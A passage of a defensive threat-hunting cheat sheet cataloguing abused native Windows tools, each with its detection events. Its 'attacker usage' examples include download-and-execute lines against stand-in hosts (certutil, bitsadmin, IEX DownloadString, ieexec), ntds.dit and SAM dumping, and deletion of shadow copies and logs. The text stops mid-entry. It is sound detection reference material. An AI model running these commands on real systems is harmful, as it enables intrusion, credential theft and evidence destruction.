# Threat Hunting Command Line Cheat Sheet

**Cross-platform DFIR quick reference for Windows, Linux and macOS.**
Native tool catalogs A-Z with suspicious parameters, deep dives on the most-abused tools, hunting playbooks and rapid triage commands.

> Version 1.1 (corrected). For authorized security, incident response and threat hunting work only.

## Table of Contents

- [How to use this sheet](#how-to-use-this-sheet)
- [1. Windows](#1-windows)
  - [1.1 Native Tool Catalog A-Z, Suspicious Parameters](#11-native-tool-catalog-a-z-suspicious-parameters)
  - [1.2 Tool Details A-Z (Most-Abused Tools)](#12-tool-details-a-z-most-abused-tools)
  - [1.3 Hunting Playbook](#13-hunting-playbook)
- [2. Linux](#2-linux)
  - [2.1 Native Tool Catalog A-Z, Suspicious Parameters](#21-native-tool-catalog-a-z-suspicious-parameters)
  - [2.2 Tool Details A-Z (Most-Abused Tools)](#22-tool-details-a-z-most-abused-tools)
  - [2.3 Hunting Playbook](#23-hunting-playbook)
- [3. macOS](#3-macos)
  - [3.1 Native Tool Catalog A-Z, Suspicious Parameters](#31-native-tool-catalog-a-z-suspicious-parameters)
  - [3.2 Tool Details A-Z (Most-Abused Tools)](#32-tool-details-a-z-most-abused-tools)
  - [3.3 Hunting Playbook](#33-hunting-playbook)
- [Appendix A: Top-10 Rapid Triage Commands per OS](#appendix-a-top-10-rapid-triage-commands-per-os)
  - [Windows](#windows)
  - [Linux](#linux)
  - [macOS](#macos)
- [Appendix B: Master Suspicious-Flags Table (Every Native Tool)](#appendix-b-master-suspicious-flags-table-every-native-tool)
  - [Windows A-Z](#windows-a-z)
  - [Linux A-Z](#linux-a-z)
  - [macOS A-Z](#macos-a-z)
- [Appendix C: Key Event IDs & Log Sources Across Platforms](#appendix-c-key-event-ids--log-sources-across-platforms)
- [Next Steps for a Real Hunt](#next-steps-for-a-real-hunt)

---

# How to use this sheet

One reference for rapid triage and deep-dive hunting: a full catalog of native command-line tools with suspicious parameters for Windows, Linux, and macOS, plus triage, persistence, network and log hunting, in a single reference.

Recommended triage order: follow this sequence on every suspect host:

- **Process/execution first**: identify what ran, from where, and when. Malicious code must execute to cause harm, so process and command-line evidence is the highest-value lead.
- **Persistence second**: find how it survives reboot. Once you know the execution, check the mechanisms that keep it alive (services, startup items, cron, launch agents).
- **Network third**: find where it communicates. Correlate the process with its connections to identify C2, beaconing, or data exfiltration.
- **Logs and artifacts last**: confirm and expand the timeline. Event logs, browser artifacts, and prefetch/shimcache data reconstruct the full kill chain.

Tool Details entries (sections 1.2, 2.2, 3.2) all use the same layout: **Example command (attacker usage)** shows how an attacker typically runs the tool, **What it does / why it is suspicious** explains each flag, **How to detect** lists the event IDs, log sources and artifacts that catch it.

Appendix usage:

- **Appendix A**: run the Top-10 rapid triage commands for the relevant OS first, they surface the most common indicators fast.
- **Appendix B**: check suspicious interpreter flags (PowerShell, bash, sh, cmd, osascript, python) when a script host appears in the process list.
- **Appendix C**: correlate the suspicious event/process timestamps against key event IDs and log sources across platforms.

# 1. Windows

This section has three parts: **Tool Catalog A-Z** (every native Windows tool with its suspicious flags), **Tool Details A-Z** (deep dives on the most-abused tools) and **Hunting Playbook** (triage commands by topic).

## 1.1 Native Tool Catalog A-Z, Suspicious Parameters

| Tool | Normal purpose | Suspicious flags / parameters | Attacker use (why it is a red flag) |
|---|---|---|---|
| arp | Display/modify ARP cache | `arp -a` | ARP table reveals other hosts on segment, quick lateral-discovery sweep |
| assoc | Show/change file-type associations (cmd.exe built-in) | `assoc .ext=evilprogid`<br>`ftype evilprogid=cmd /c <Place Holder>` | Repoint extension to attacker handler, execution/persistence on file open |
| at | Schedule one-time jobs (legacy, superseded by schtasks, jobs invisible to Task Scheduler GUI on Win8+) | `at \\host HH:MM /interactive cmd /c <Place Holder>`<br>`at /delete /yes` | Legacy scheduled-task persistence that evades Task Scheduler monitoring |
| attrib | Show/change file attributes | `+h`<br>`+s`<br>`+r`<br>`-h -s -r` | Hide malware from listings and default `dir`, reveal-attributes cleanup after hiding |
| bcdedit | Manage Boot Configuration Data | `/set {globalsettings} advancedoptions true`<br>`/set {default} recoveryenabled no`<br>`/delete {id}` | Force Safe-Mode boot (persistent UAC-bypass vector), disable recovery/diagnostics |
| bitsadmin | Create/manage BITS background transfer jobs | `/create`<br>`/addfile`<br>`/setnotifycmdline`<br>`/setcustomheaders`<br>`/resume`<br>`/transfer` | Download payloads over trusted BITS channel, `/setnotifycmdline` runs a command when job completes |
| cacls | Change ACLs (legacy, superseded by icacls) | `cacls <file> /e /g everyone:F`<br>`/t` | Grant full control, permission escalation / disabling protections on files |
| certoc | Cert auto-enrollment / OCSP cache maintenance | `-LoadDLL <dll>` | Loads arbitrary DLL (signed-binary proxy execution) |
| certreq | Request/install certificates from a CA | `-Post -config <URL> <file> [out.txt]` | Download or exfil files via HTTP POST masquerading as CA traffic |
| certutil | Certificate services utility, dump/encode certs | `-urlcache -split -f <URL> <file>`<br>`-encode`<br>`-decode`<br>`-exportPFX -password`<br>`-verifyctl`<br>`-dump` | Canonical download primitive (urlcache), base64 deobfuscation, export cert+key for AD CS abuse |
| cipher | Encrypt/decrypt files, wipe free space | `/w:C:\`<br>`/e`<br>`/d`<br>`/u /n` | `/w` overwrites deleted-file remnants (forensic evidence destruction), encrypt for cover |
| clip | Pipe output to the clipboard | `cmd /c type <secret> \| clip` | Steal clipboard contents or copy sensitive data for pickup |
| cmd | Windows command shell (cmd.exe) | `/c`<br>`/k`<br>`/q /c`<br>`/v:on` | Run arbitrary commands, classic execution proxy from Office/Outlook parents |
| cmdkey | Manage cached credentials (Credential Manager) | `/add:target`<br>`/generic:target`<br>`/user:`<br>`/pass:`<br>`/list` | Store reusable creds for lateral movement, `/list` harvests what is cached |
| cmdl32 | Connection Manager autodial download | `/vpn /lan <path\config>` | Downloads file from URL embedded in a crafted config (saved as `VPN*.tmp` in `%TMP%`) |
| cmstp | Install Connection Manager service profiles | `/ni`<br>`/s`<br>`/au`<br>`/c`<br>`.inf` | Silent INF install that runs commands / loads DLLs, often with elevation bypass |
| comp | Compare two files byte-by-byte | `/c`<br>`/n=<n>`<br>`/a` | Rarely abused, can verify staged copies |
| compact | Compress files/folders (NTFS) | `/c`<br>`/u`<br>`/s`<br>`/i` | Compress stolen data pre-exfil or hide files |
| control | Open Control Panel items | `control.exe <dll>`<br>`<name.cpl>`<br>`<name.dll>,<func>` | Load arbitrary DLL/CPL in explorer context (LOLBin execution) |
| copy | Copy files (cmd.exe built-in) | `/y`<br>`/b`<br>`+` | Stage payloads into user-writable dirs, overwrite targets, concatenate file parts |
| csc | C# compiler (ships with .NET Framework, not core OS) | `/out:<file>.exe`<br>`/target:exe`<br>`/reference:` | Compile payloads on target to bypass AV signatures |
| cscript | Run Windows Script Host scripts from console | `//e:vbs`<br>`//e:js`<br>`//nologo`<br>`//b` | Executes VBS/JS payloads, renamed `.txt`/`.jpg` script drop |
| curl | Web transfer (native since Win10 1803, older = third-party) | `-k`<br>`-o`<br>`-O <file>`<br>`--data`<br>`--data-binary @file` | Stage payloads from / exfil data to C2, TLS checks disabled |
| del | Delete files (cmd.exe built-in) | `/f`<br>`/s`<br>`/q`<br>`/a` | Silent recursive deletion incl. hidden/read-only, cleanup, log purge, tool removal |
| diantz | Cabinet maker (legacy, superseded by makecab) | `/f <ddf>`<br>`/D` | Build CAB archives of collected data, rarely seen in legit admin use |
| dir | List directory contents (cmd.exe built-in) | `/a`<br>`/s`<br>`/b`<br>`/q`<br>`/x` | Recursive hidden-file listing to map targets, find payloads, validate access |
| diskpart | Disk/partition/volume management | `/s <script>`<br>`select disk`<br>`clean`<br>`delete partition`<br>`attach vdisk`<br>`create vdisk` | Scripted destructive disk ops or mounting attacker VHDs for staging |
| diskshadow | Volume Shadow Copy Service scripting | `/s <script>`<br>`exec <exe>` | Script shadow-copy of `C:` and copy `ntds.dit` (VSS-evasion dump) |
| dism | Windows image servicing / deployment | `/image:<wim>`<br>`/apply-image`<br>`/add-driver`<br>`/online /enable-feature` | Modify offline images to add persistence/unattended settings, enable risky features |
| dllhost | COM surrogate host | `/Processid:{GUID}` | Executes COM objects / DLLs in a trusted signed process name |
| driverquery | List loaded kernel drivers | `/v`<br>`/fo csv`<br>`/si` | Enumerate drivers to fingerprint AV/EDR/agents before evasion |
| dsadd | Create AD objects | `dsadd user <dn> -pwd <pwd> -memberof <group>` | Create backdoor accounts, add them to privileged groups |
| dsget | Read AD object attributes | `dsget user <dn> -memberof -samid -pwdneverexpires` | Harvest group memberships and account attributes to plan privilege escalation |
| dsmod | Modify AD objects | `dsmod user <dn> -pwd <pwd> -memberof CN=Domain Admins<Place Holder>` | Reset passwords / escalate existing accounts (persistence or takeover) |
| dsmove | Move AD objects between containers | `dsmove <dn> -newparent OU=<Place Holder>` | Move accounts into weak-policy OUs or off targeted containers |
| dsquery | Query AD for objects | `* -filter "(objectCategory=user)" -limit 0`<br>`dsquery user`<br>`dsquery group` | Bulk-enumerate users, groups, computers for targeting |
| esentutl | ESE database management (repair/copy) | `/y <db> /d <dest> /o`<br>`/p <db>`<br>`/c`<br>`/r` | Offline copy of `ntds.dit`/SAM/SYSTEM without VSS, `/p` manipulates the copy |
| eventvwr | Event Viewer MMC snap-in | `HKCU\Software\Classes\mscfile\shell\open\command` | Signed binary runs attacker command on launch (UAC-bypass/execution trick) |
| expand | Expand CAB files | `-f:*`<br>`/d`<br>`/r` | Extract staged CAB archives, rarely abused |
| explorer | Windows shell / file manager | `/root,"<path.exe>"`<br>`explorer.exe <exe>` | Spawns a binary with new explorer.exe parent, breaks process tree, evades EDR |
| extrac32 | CAB extraction utility | `/Y`<br>`/E`<br>`/L <dest>` | Extract attacker CABs to execution paths, masquerades as innocuous helper |
| findstr | Search files for strings | `/s`<br>`/i`<br>`/m`<br>`/n`<br>`*.txt *.xml *.config *.log` | Grep files for plaintext passwords, keys, configs (credential mining) |
| forfiles | Batch-process files matching a mask | `/p`<br>`/m`<br>`/c "cmd /c <Place Holder>"` | Indirect command execution with forfiles as parent, drops/launches payloads |
| format | Format volumes | `format <drive>: /q /y /fs:<Place Holder>` | Quick silent wipe of volumes/drives, destruction or evidence removal |
| fsutil | Filesystem/volume utilities | `fsutil usn deletejournal /d C:`<br>`fsutil file createnew <f> <bytes>` | Delete the USN journal (kills forensic change tracking), create decoy/spacer files |
| ftp | File Transfer Protocol client | `-s:<script>`<br>`-n`<br>`-i`<br>`open/get/put` | Scripted bulk transfer, staging or exfiltration over plaintext FTP |
| gacutil.exe (third-party.NET SDK) | Installs assemblies into the Global Assembly Cache | `/i <assembly.dll>`<br>`/if`<br>`/u <assembly>`<br>`/il <list.txt>` | Registers attacker .NET assemblies so they load at runtime, GAC abuse for stealth persistence |
| Get-WmiObject (gwmi, PowerShell) | Queries WMI classes locally/remotely | `gwmi Win32_Process`<br>`Win32_Service`<br>`Win32_ComputerSystem -ComputerName <host>` | Remote WMI enumeration of processes/services/users, pairs with wmiexec-style execution |
| getmac.exe | Prints MAC addresses (local/remote) | `/s <host> /u <user> /p <pass>` | Remote network/enumeration sweep and lateral-movement prep, odd against many hosts |
| gpresult.exe | Shows applied Group Policy | `/R /Z /H <report.html> /USER <user>` | Maps the domain's policy landscape (GPO discovery) before targeting |
| gpupdate.exe | Forces a policy refresh | `/force /target:user /sync /boot` | Instantly applies attacker-modified GPOs, its presence implies prior GPO tampering |
| hh.exe | Opens Compiled HTML Help (.chm) files | `hh.exe <payload.chm>`<br>`hh.exe "http://host/evil.chm"`<br>`mk:@MSITStore:` | CHM pages embed scriptable JScript/Shortcut objects, opens and executes embedded payload, then spawns `cmd`/`powershell`, signed proxy exec |
| hostname.exe | Prints the computer name | None | Host fingerprinting inside scripts right before lateral movement |
| icacls.exe | Manages file/folder ACLs | `<file> /grant Everyone:F /T /C /Q`<br>`/inheritance:r`<br>`/setowner`<br>`/remove` | Loosens ACLs to drop/execute payloads, strips inherited ACLs to lock investigators out |
| ie4uinit.exe | IE user-mode initialization | `-basesettings`<br>`ie4uinit.inf` | INF/SCT fetch-execute: loads COM scriptlets from remote servers, seen with /FIN6 (more_eggs, Cobalt Strike), benign flag `-ClearIconCache` exists |
| ieexec.exe | .NET IE execution host (runs managed apps) | `ieexec.exe <URL-to-assembly>`<br>`http://attacker/test64.exe` | Microsoft-signed binary that executes remote managed .NET assemblies, bypassing AppLocker/allowlists |
| iexpress.exe | Creates self-extracting CAB/EXE packages | `iexpress /N /Q /M <payload.sed>`<br>`/Q /C:"cmd /c <Place Holder>"` | Builds silent self-extracting installer that auto-runs an arbitrary command, repackaging malware into signed-looking installers |
| iisreset.exe | Stops/starts IIS and its services | `/start /stop /restart /timeout <sec>` | Restarts IIS to activate malicious ISAPI filters/modules or planted webshells |
| InstallUtil.exe | Installs .NET assemblies via installer classes | `/logfile= /LogToConsole=false /U <assembly>` | `[System.ComponentModel.RunInstaller(true)]` class executes code on Install/Uninstall, signed MS binary used for AppLocker bypass |
| ipconfig.exe | Shows TCP/IP configuration | `/all`<br>`/displaydns`<br>`/flushdns` | Network/DNS-cache recon, `/flushdns` wipes evidence of malicious DNS lookups |
| klist.exe | Lists/purges cached Kerberos tickets | `klist get <SPN>`<br>`klist get cifs/DC01`<br>`klist purge`<br>`klist tgt`<br>`klist -li 0x3e7` | `get <SPN>` force-requests a TGS per SPN, Kerberoasting prep (4769 spikes), `purge` flushes tickets to force re-auth |
| ksetup.exe | Configures Kerberos realm/domain mapping | `/setdomain <realm>`<br>`/mapuser <principal> <acct>`<br>`/addkdc` | Redirects authentication to an attacker-controlled realm (ticket redirection) |
| ktpass.exe | Creates service-account SPN mappings/keytabs | `/mapuser <acct> /pass <pw> /ptype KRB5_NT_PRINCIPAL /out <file.keytab>` | Exports service account keys into keytabs, key extraction for credential forging |
| lodctr.exe | Registers performance counter DLLs | `/M:<manifest.xml>`<br>`/r` | Manifest points at an attacker DLL loaded as a perf-counter provider (boot-time load), `/r` with a crafted config tampers counter registry to blind monitoring |
| logman.exe | Manages ETW sessions / data collector sets | `logman create counter <name> -rc <task> -u <user> -b/-e <time> -r` | `-rc` runs a scheduled task every time the log closes, recurring command execution / persistence disguised as perf logging |
| logoff.exe | Logs off user sessions | `logoff <sessionid> /server:<host>` | Kills other users'/admins' sessions to hide activity or clear a hijack target |
| lpksetup.exe | Installs/removes Windows language packs | `/i * /s /p <path>`<br>`/u <lang>` | Loads resources from its own directory, dropped `lpksetup.exe` + malicious `lpksetup.dll` = DLL sideloading, silent pack install from a share = tamper |
| makecab | Creates CAB archives | `<file>`<br>`/f <list.txt>`<br>`/d CabinetName=<Place Holder>` | Archive/compress staged data before exfil |
| mklink | Creates symbolic links/junctions | `/D <link> <target>`<br>`/J <link> <target>` | Path redirection to evade controls, junction UAC bypass |
| mofcomp | Compiles WMI MOF files | `<file>.mof` | Malicious MOF installs WMI event-subscription persistence |
| mountvol | Mounts volumes without drive letters | `<path> \?\Volume{GUID}` | Mount hidden volumes, volume enumeration |
| msbuild | Builds .NET projects (Visual Studio compiler) | `<payload>.csproj`<br>`/p:<Place Holder>` | Executes inline C# task code via signed MS utility, AppLocker/AMSI bypass |
| msdt | Runs Microsoft Support Diagnostics packages | `ms-msdt:/id PCWDiagnostic /skip /param "IT_BrowseForFile=<Place Holder>"`<br>`msdt.exe /id <diag> /filename <file>` | Follina-style code exec from Office/HTML with signed binary |
| mshta | Runs HTML Applications (HTA) | `<url>.hta`<br>`javascript:<Place Holder>`<br>`vbscript:<Place Holder>` | Launches remote/scripted HTA payloads, classic Office/browser child |
| msiexec | Installs/uninstalls MSI packages | `/i <evil.msi> /qn /quiet`<br>`/a`<br>`/j`<br>`/x` | Silent MSI payload install, `/a` admin-mode extract |
| msinfo32 | System information collector | `/report <file>`<br>`/computer <host>` | Dumps OS/host data to file for staging |
| mstsc | Remote Desktop client | `/v:<host>`<br>`/admin` | RDP-based remote access/lateral movement |
| nbtstat | NetBIOS name/cache queries | `-a <host>`<br>`-A <ip>`<br>`-c` | Enumerate NetBIOS names/sessions for pivoting |
| net | Network/account/service management suite | `user x p /add`<br>`localgroup administrators x /add`<br>`group <Place Holder> /domain`<br>`share`<br>`use \\h\c$`<br>`time` | Account creation, privesc, share enumeration, SMB lateral movement |
| netdom | Domain join/query utility | `query workstation /domain:<dom>`<br>`query fsmo` | AD domain/FSMO recon without offensive tooling |
| netsh | Network/firewall/WLAN configuration | `advfirewall set allprofiles state off`<br>`wlan show profile <SSID> key=clear`<br>`interface portproxy add v4tov4 listenport=<p> connectaddress=<ip>`<br>`advfirewall firewall add rule <Place Holder> action=allow` | Firewall disable, Wi-Fi password theft, portproxy tunneling/persistence |
| netstat | Displays network connections | `-ano`<br>`-b` | Map listening ports and established C2 connections |
| nltest | NT LAN Manager domain utility | `/dclist:<dom>`<br>`/dsgetdc:<dom>`<br>`/domain_trusts /all_trusts` | Enumerate DCs/trusts (pre-BloodHound recon) |
| nslookup | DNS lookup client | `-type=TXT <sub>.<dom> <server>` | DNS TXT exfil and C2 channel, manual DNS recon |
| ntdsutil | Active Directory database utility | `"activate instance ntds" "ifm" "create full <dir>"` | Offline ntds.dit dump, full domain credential theft |
| odbcconf | Configures ODBC drivers/data sources | `/S /A {regsvr <dll>}` | Loads arbitrary DLL via regsvr action (Squiblydoo variant) |
| openfiles | Lists files opened locally/remotely (needs admin + "maintain objects list" enabled) | `/query /fo csv /v`<br>`/disconnect /id <id>` | Enumerate open files/shares, drop victim connections |
| pathping | Ping+tracert route analyzer | `<host>`<br>`-n` | Low-noise latency/route profiling |
| ping | ICMP reachability test | `-t <host>`<br>`-n 1 -l <size>` | Beacon timing/C2 channel, reachability scans |
| pnputil | Driver package management | `/add-driver <inf> /install`<br>`/delete-driver <inf>` | Install or remove kernel drivers (rootkit helpers) |
| printbrm | Print backup/restore migration tool | `-b -d <dir> -f <out.zip>`<br>`-r -f <zip> -d <dir>` | Compress/extract arbitrary files (incl. ADS) for staging |
| psexec | Remote process execution (Sysinternals) (third-party) | `\\host -u user -p pass <cmd>` | De facto lateral movement, installs PSEXESVC service |
| psr | Problem Steps Recorder | `/start /output <file.zip> /sc 1 /gui 0`<br>`/stop` | Silent screenshot/activity recording of user session |
| query | Queries sessions/processes | `user`<br>`session`<br>`process`<br>`termserver` | Logged-on user/session enumeration (qwinsta alias) |
| quser | Lists logged-on users | `/server:<host>` | Identify session targets for lateral movement |
| reg | Registry console tool | `add HKLM\<Place Holder> /v <n> /t <t> /d <d> /f`<br>`save HKLM\SAM <file>`<br>`export`<br>`query` | Persistence keys, SAM/SYSTEM hive theft, config tampering |
| regasm | Registers .NET assemblies as COM | `<dll>`<br>`/U <dll>` | Loads .NET DLL and runs `[ComRegisterFunction]` code, AWL bypass |
| regedit | Registry editor/import-export | `/s <file.reg>`<br>`/e <file>` | Silent policy/startup-key injection, hive staging |
| regini | Scripted registry modification (legacy, dropped from default modern Windows) | `<script.ini>`<br>`-m \\host <file>` | Bulk/remote registry edits without reg |
| regsvcs | Installs .NET services into COM+ | `<dll>` | Same family as RegAsm, trusted DLL load/execution proxy |
| regsvr32 | Registers COM DLLs | `/s /n /u /i:<url>.sct scrobj.dll` | Squiblydoo, download+execute SCT script through scrobj |
| replace | Replaces files in destination dir | `/a`<br>`/r`<br>`/w`<br>`/s` | Overwrite legitimate binaries with malware copies |
| robocopy | Robust file copy/mirror | `<src> <dest> /E /MIR /COPYALL /R:0 /W:0` | Bulk collection/staging, mirror victim shares |
| route | Manipulates IP routing table | `print`<br>`add <dest> mask <mask> <gw>` | Route changes for tunneling/exfil paths |
| rpcping | RPC connectivity tester | `/s <host>`<br>`/u <user> /p <pass>` | RPC service probing and credential testing |
| runas | Runs a program as another user | `/user:DOMAIN\user <cmd>`<br>`/netonly /user:<Place Holder>`<br>`/savecred` | Privilege/domain escalation, saved-credential abuse |
| rundll32 | Runs DLL entry points | `javascript:"\..\mshtml,RunHTMLApplication ";<Place Holder>`<br>`<dll>,<entry>` | Inline JS via mshtml, exotic DLL entry-point calls |
| sc | Service control manager | `create <svc> binPath= "cmd.exe /c <Place Holder>" start= auto`<br>`config`<br>`start`<br>`\\host start` | Service persistence/privesc (note: space required after `=`) |
| schtasks | Scheduled task management | `/create /tn <n> /tr "cmd /c <Place Holder>" /sc onlogon\|onstart\|minute /ru SYSTEM /rl highest /f` | Persistence with SYSTEM-level execution |
| secedit | Security policy editor | `/export /cfg <file>` | Dump local security/password policy for targeting |
| sort | Sorts text files/stdin | `< file`<br>`/o <out>`<br>`/unique`<br>`/rec <n>` | File-read/redirect gadget, data staging |
| subst | Maps a drive letter to a folder | `<X:> <dir>`<br>`/d X:` | Obscure paths to evade path-based detections |
| syncappvpublishingserver | App-V publishing server client (App-V component, absent without App-V) | `"n;(New-Object Net.WebClient).DownloadString('http://x/a.ps1')\|IEX"` | PowerShell injection host, should never run unless App-V deployed |
| systeminfo | Dumps OS/hardware/patch info | `/s <host> /u <u> /p <p>` | Host recon: build, patch level, hostname |
| takeown | Takes ownership of files | `/f <path> /a /r /d y` | Own protected files (AV/EDR binaries, hives) |
| taskkill | Kills processes | `/f /im <proc>`<br>`/pid <id>`<br>`/t`<br>`/s \\host` | Kill AV/EDR/agents to stop detection |
| tasklist | Lists running processes | `/v /svc`<br>`/s <host> /u /p`<br>`/fi "imagename eq <Place Holder>"` | Process/AV-EDR inventory, remote enumeration |
| tftp | TFTP client (optional feature, often absent) | `-i <host> GET <file>`<br>`PUT` | Legacy file transfer to/from C2 |
| tracert | Traceroute | `-d <host>` | Network topology mapping |
| type | Prints file contents | `<file>` | Read data files for staging/exfil |
| vssadmin | Volume Shadow Copy administration | `delete shadows /all /quiet` | Shadow-copy deletion, ransomware anti-recovery |
| wbadmin | Windows backup utility | `delete backup -keepVersions:0` | Wipe system backups before recovery extortion |
| wevtutil | Event log management | `cl <log>`<br>`clear-log <log>`<br>`epl <log> <file>` | Clear or export audit logs, anti-forensics |
| where | Locates files | `/r <dir> <pattern>` | Find writable binaries/tools, binary discovery |
| whoami | Shows current user/context | `/all`<br>`/priv`<br>`/groups`<br>`/user` | Privilege/group recon before privesc |
| winrm | WinRM client/management | `invoke Create wmicimv2/Win32_Process @{CommandLine="cmd /c <Place Holder>"} -r:<host>` | Native WinRM remote exec over 5985/5986 |
| wmic | WMI management CLI (deprecated, removed by default on Win11 24H2/Server 2025) | `process call create "cmd /c <Place Holder>"`<br>`/node:<host>`<br>`/user:<u> /password:<p>` | Local/remote process creation, env/process recon |
| wscript | Runs VBS/JS scripts (GUI host) | `<script.vbs>`<br>`//nologo //e:vbscript` | Executes payload/dropper scripts, phishing attachment pattern |
| wsreset | Resets Windows Store cache | `HKCU\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command` | Signed UAC bypass, runs attacker command at high integrity |
| wuauclt | Windows Update AutoUpdate client (legacy, absent on Win11) | `/UpdateDeploymentProvider <dll> /RunHandlerComServer` | Signed-binary DLL load proxy |
| xcopy | Extended file copy | `<src> <dest> /E /H /I /Y /Q /C` | Recursive data staging/collection |

## 1.2 Tool Details A-Z (Most-Abused Tools)

### attrib

**Example command (attacker usage):**

```
attrib +h +s +r C:\Users\Public\payload.exe
```

**What it does / why it is suspicious:**

- `+h +s +r`: hidden + system + read-only, hides the file from Explorer and default `dir` listings and resists casual deletion.

**How to detect:**

- Sysmon EID 1 for `attrib` on user-writable paths (legit use is almost always on C:\Windows/system files), EID 11 for hidden-attribute file creation, Security 4688.

### bcdedit

**Example command (attacker usage):**

```
bcdedit /set {globalsettings} advancedoptions true
bcdedit /set {default} recoveryenabled no
```

**What it does / why it is suspicious:**

- `{globalsettings} advancedoptions true`: forces the Safe Mode/advanced-boot prompt on every boot, a persistent UAC-bypass trigger.
- `recoveryenabled no` / `bootstatuspolicy ignoreallfailures`: suppresses recovery and boot-failure reporting, hiding system tampering.

**How to detect:**

- Sysmon EID 1 for `bcdedit /set` or `/delete` (rare in normal ops), Sysmon EID 12/13 writes to the BCD hive, Security 4688, flag any non-`/enum` invocation.

### bitsadmin

**Example command (attacker usage):**

```
bitsadmin /create /download JOB
bitsadmin /addfile JOB http://C2/p.exe C:\Temp\p.exe
bitsadmin /setnotifycmdline JOB cmd.exe "cmd /c C:\Temp\p.exe"
bitsadmin /resume JOB
```

**What it does / why it is suspicious:**

- `/create` + `/addfile` + `/resume`: transfers a file from an attacker URL, BITS traffic is trusted by AV and may bypass proxies.
- `/setnotifycmdline`: runs a command when the job completes, download plus execution in one signed utility.

**How to detect:**

- Microsoft-Windows-Bits-Client/Operational job events, Sysmon EID 1 (`bitsadmin` with `/addfile`/`/setnotifycmdline`) and EID 3 network to non-Microsoft IPs, Security 4688.

### certutil

**Example command (attacker usage):**

```
certutil -urlcache -split -f http://C2/payload.exe C:\Users\Public\p.exe
certutil -decode stage.txt payload.exe
certutil -exportPFX -password Pass123 "My" store.pfx
```

**What it does / why it is suspicious:**

- `-urlcache -split -f`: downloads a remote file to disk (cache-split, force overwrite), the canonical Windows download primitive.
- `-decode` (`-encode`): base64-decode a staged text payload into a dropped binary (deobfuscation).
- `-exportPFX -password`: exports user/machine certificates with private keys, cert theft for AD CS abuse.

**How to detect:**

- Sysmon EID 1 / Security 4688 with CommandLine containing `urlcache`, `-split`, `-f`, or `encode`/`decode` outside a cert cache dir, Sysmon EID 11 for the dropped `.exe`/`.pfx`, parent usually `powershell`/`cmd`.

### cmdkey

**Example command (attacker usage):**

```
cmdkey /generic:DC01 /user:CORP\admin /pass:Winter2026!
cmdkey /list
```

**What it does / why it is suspicious:**

- `/generic:` (or `/add:`) + `/user` + `/pass`: stores plaintext credentials in Credential Manager for later reuse (RDP/UNC/runas), also a persistence-like foothold.
- `/list`: enumerates every cached credential on the box (harvesting).

**How to detect:**

- Sysmon EID 1 with `cmdkey /add`, `/generic`, or `/list`, Sysmon EID 12/13/14 registry writes under Credential Manager, Security 4688, correlate with subsequent logon to the target host.

### cmstp

**Example command (attacker usage):**

```
cmstp.exe /ni /s C:\Users\Public\evil.inf
```

**What it does / why it is suspicious:**

- `/ni`: no user interface, `/s`: silent, hides all install prompts.
- The attacker INF can load a DLL via `AddPerUserAssoc`/`Add-Command` and escalate privileges (UAC bypass) because cmstp is a Microsoft-signed binary.

**How to detect:**

- Sysmon EID 1 for `cmstp.exe` with `/ni` or `/s`, EID 11 `.inf` created in temp/user dirs, child `rundll32` spawned from cmstp, Security 4688.

### cscript

**Example command (attacker usage):**

```
cscript //nologo //e:vbs C:\Users\Public\evil.vbs
```

**What it does / why it is suspicious:**

- `//e:vbs`/`//e:js`: forces a script engine, letting renamed `.txt`/`.jpg` files execute as VBS/JS.
- `//nologo`, `//b`: quiet, background, reduces console noise.

**How to detect:**

- Sysmon EID 1 for `cscript`/`wscript` with script paths under user-writable dirs (AppData, Temp, Public, Downloads), EID 11 (script file written) followed shortly by execution, parents `explorer`, `cmd`, or `outlook`.

### esentutl

**Example command (attacker usage):**

```
esentutl /y C:\Windows\NTDS\ntds.dit /d C:\Temp\ntds.dit /o
esentutl /p C:\Temp\ntds.dit
```

**What it does / why it is suspicious:**

- `/y <src> /d <dest> /o`: copies the live database offline (no log tail), dump ntds.dit, SAM, or SYSTEM without invoking VSS.
- `/p`: "repair" pass that validates/patches the copied DB so offline hash extraction succeeds.

**How to detect:**

- Sysmon EID 1 with `/y` or `/p` referencing `ntds.dit`/`SAM`/`SYSTEM`, Security 4663/4656 file accesses on NTDS.dit (with SACL), 4688, same-window appearance of copied files in temp.

### findstr

**Example command (attacker usage):**

```
findstr /s /i /m "password" C:\Users\*.txt C:\*.xml C:\*.config
```

**What it does / why it is suspicious:**

- `/s`: recurse subdirectories, `/i`: case-insensitive, `/m`: print only filenames, greps whole user/app tree for secrets.

**How to detect:**

- Sysmon EID 1 for `findstr` targeting `.config`/`.xml`/`.txt`/`.db` under user profiles or app data (legit use is ad-hoc in CWD), Security 4688, correlate with later authentication or exfil.

### forfiles

**Example command (attacker usage):**

```
forfiles /p C:\Windows /m svchost.exe /c "cmd /c C:\Temp\evil.exe"
```

**What it does / why it is suspicious:**

- `/c` with a `cmd /c <Place Holder>` (or `powershell`) command: executes arbitrary code while looking like a file-retrieval utility, breaks the process tree (parent becomes `forfiles`).

**How to detect:**

- Sysmon EID 1 with `forfiles` CommandLine containing `/c` plus `cmd`/`powershell`, Security 4688, parent-child anomaly `forfiles` → `cmd` → payload.

### hh.exe

**Example command (attacker usage):**

```text
hh.exe http://attacker/help.chm
hh.exe C:\Users\Public\report.chm
```

**What it does / why it is suspicious:**

- CHM files are HTML with scriptable Shortcut/ActiveX objects, opening one triggers embedded code execution inside `hh.exe` (spawns `mshta`/`cmd`/`powershell`).

**How to detect:**

- 4688/Sysmon Event 1, Image=`hh.exe` with non-help-file argument, or hh.exe spawning an interpreter, collect CHM origin (rare in enterprise, any CHM from email/web is suspect).

### icacls.exe

**Example command (attacker usage):**

```text
icacls C:\Users\Public\payload.exe /grant Everyone:F /T /C /Q
icacls C:\Windows\Temp /inheritance:r /setowner attacker
```

**What it does / why it is suspicious:**

- `/grant Everyone:F` opens files for mass execution, `/inheritance:r` strips inherited ACLs (anti-forensics, locks out SOC/IR), `/setowner` stealth-takes ownership, `/T /C /Q` recurse/continue/quiet.

**How to detect:**

- Sysmon Event 1 for `icacls` (rare on endpoints), Security 4663 (requires SACL) and 4688, hunt `/grant` containing Everyone/Anonymous, changes under System32 or admin shares are high value.

### ie4uinit.exe

**Example command (attacker usage):**

```text
xcopy C:\Windows\System32\ie4uinit.exe %APPDATA%\microsoft\
echo [Strings]> %APPDATA%\microsoft\ie4uinit.inf
%APPDATA%\microsoft\ie4uinit.exe -basesettings
```

**What it does / why it is suspicious:**

